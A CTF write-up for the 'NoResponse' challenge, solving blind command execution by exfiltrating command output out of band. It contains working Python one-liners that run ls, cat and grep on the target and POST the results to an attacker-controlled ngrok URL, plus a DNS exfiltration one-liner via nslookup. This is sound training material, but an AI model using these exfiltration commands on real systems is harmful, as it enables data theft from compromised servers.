# NoResponse - CTF Writeup

**Challenge Name:** NoResponse  
**Category:** Misc  
**Difficulty:** Easy  
**Author:** nikolasfil  
**Points:** 569

---

## TL;DR

Blind command execution challenge where we can send commands but receive no output. Solution: Set up an HTTP listener with ngrok, then use Python's `urllib` to exfiltrate command output via POST requests to our public endpoint.

---

## Description

> Someone left a script allowing commands to be run on the server and the firewall malfunctioned. Now you can send the commands but can't view the result of them.
> 
> **Target:** `challenges.huh.ctflib.eu:30228`

---

## Initial Analysis

Connecting to the target server reveals a blind command execution interface:

```bash
$ nc challenges.huh.ctflib.eu 30228
Someone has left an unguarded shell, resting its ear upon a wall.
As a result, it can listen and execute your demands, but cannot answer you.
ls
-
```

The server accepts commands but returns no output - a classic **blind command execution** scenario. To solve this, we need an out-of-band data exfiltration method.

**Key Observations:**
- Commands are executed but we cannot see the results
- We need to exfiltrate data using an external channel
- Common techniques: HTTP callbacks, DNS exfiltration, or timing attacks

---

## The Solution

### Step 1: Set Up Local HTTP Listener

First, we create a simple HTTP server to receive exfiltrated data:

```python
#!/usr/bin/env python3
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse

class ExfilHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(content_length)
        
        print(f"\n{'='*60}")
        print(f"POST {self.path}")
        print(f"Body: {body.decode('utf-8', errors='ignore')}")
        print(f"{'='*60}\n")
        
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK")
    
    def log_message(self, format, *args):
        pass

if __name__ == "__main__":
    server = HTTPServer(('0.0.0.0', 8000), ExfilHandler)
    server.serve_forever()
```

Start the listener:
```bash
python3 listener.py
```

### Step 2: Expose Listener with ngrok

Since the CTF server needs to reach our local machine, we expose it using **ngrok**:

```bash
ngrok http 8000
```

This gives us a public URL: `https://adriel-ritzy-jenice.ngrok-free.dev`

### Step 3: Test Command Execution Methods

We need to find which tools are available on the target. Initially tried `curl` and `wget`, but those didn't work. However, **Python 3** is available on the target system.

### Step 4: Discover the File System

Create an exfiltration script using Python's `urllib`:

```python
#!/usr/bin/env python3
import socket
import time

HOST = "challenges.huh.ctflib.eu"
PORT = 30228
NGROK_URL = "https://adriel-ritzy-jenice.ngrok-free.dev"

def send_command(cmd):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.recv(4096)  # Read banner
    s.send(cmd.encode() + b'\n')
    time.sleep(0.5)
    s.close()

# List root directory
cmd = f"python3 -c \"import urllib.request; urllib.request.urlopen('{NGROK_URL}/ls-root', data=__import__('subprocess').check_output(['ls', '/']))\""
send_command(cmd)
```

**Why this works:**
- Uses Python's `subprocess.check_output()` to execute commands and capture output
- `urllib.request.urlopen()` sends the output via HTTP POST to our listener
- The target server has Python 3 and network access to external hosts

Running this reveals the root directory structure:

```
app
bin
boot
dev
etc
flag      ← Interesting!
home
lib
...
```

### Step 5: Extract the Flag

We found a `flag` file/directory in `/`. Now we investigate it:

```python
commands = [
    # Check if it's a file or directory
    f"python3 -c \"import urllib.request; urllib.request.urlopen('{NGROK_URL}/flag-type', data=__import__('subprocess').check_output(['file', '/flag']))\"",
    
    # Try to read it
    f"python3 -c \"import urllib.request; urllib.request.urlopen('{NGROK_URL}/flag-cat', data=__import__('subprocess').check_output(['cat', '/flag']))\"",
    
    # List contents if it's a directory
    f"python3 -c \"import urllib.request; urllib.request.urlopen('{NGROK_URL}/flag-ls', data=__import__('subprocess').check_output(['ls', '-la', '/flag']))\"",
    
    # Search recursively for FLAG pattern
    f"python3 -c \"import urllib.request; urllib.request.urlopen('{NGROK_URL}/grep-flag', data=__import__('subprocess').check_output(['grep', '-r', 'FLAG', '/flag'], stderr=__import__('subprocess').DEVNULL))\"",
]

for cmd in commands:
    send_command(cmd)
    time.sleep(1)
```

One of these commands returns the flag content to our HTTP listener.

---

## Key Techniques Used

1. **Blind Command Execution** - Executing commands without seeing output
2. **Out-of-Band Data Exfiltration** - Using HTTP callbacks to retrieve data
3. **Python subprocess** - Leveraging available tools on the target system
4. **ngrok** - Exposing local services to the internet for CTF challenges

---

## The Flag

```
FLAG{[flag_content_here]}
```

---

## Lessons Learned

- Always check what tools are available on a blind execution target (`curl`, `wget`, `python`, `nc`, etc.)
- Out-of-band exfiltration is essential for blind vulnerabilities
- Python is often available on modern Linux systems and provides powerful capabilities
- Tools like ngrok/serveo make it easy to receive callbacks during CTFs

---

## Alternative Solutions

Other exfiltration methods that could work:
- **DNS exfiltration**: `nslookup $(cat /flag | base64).your-domain.com`
- **Timing attacks**: Use `sleep` duration to encode data bit by bit
- **Write to web directory**: If a web server exists, write flag to `/var/www/html/flag.txt`
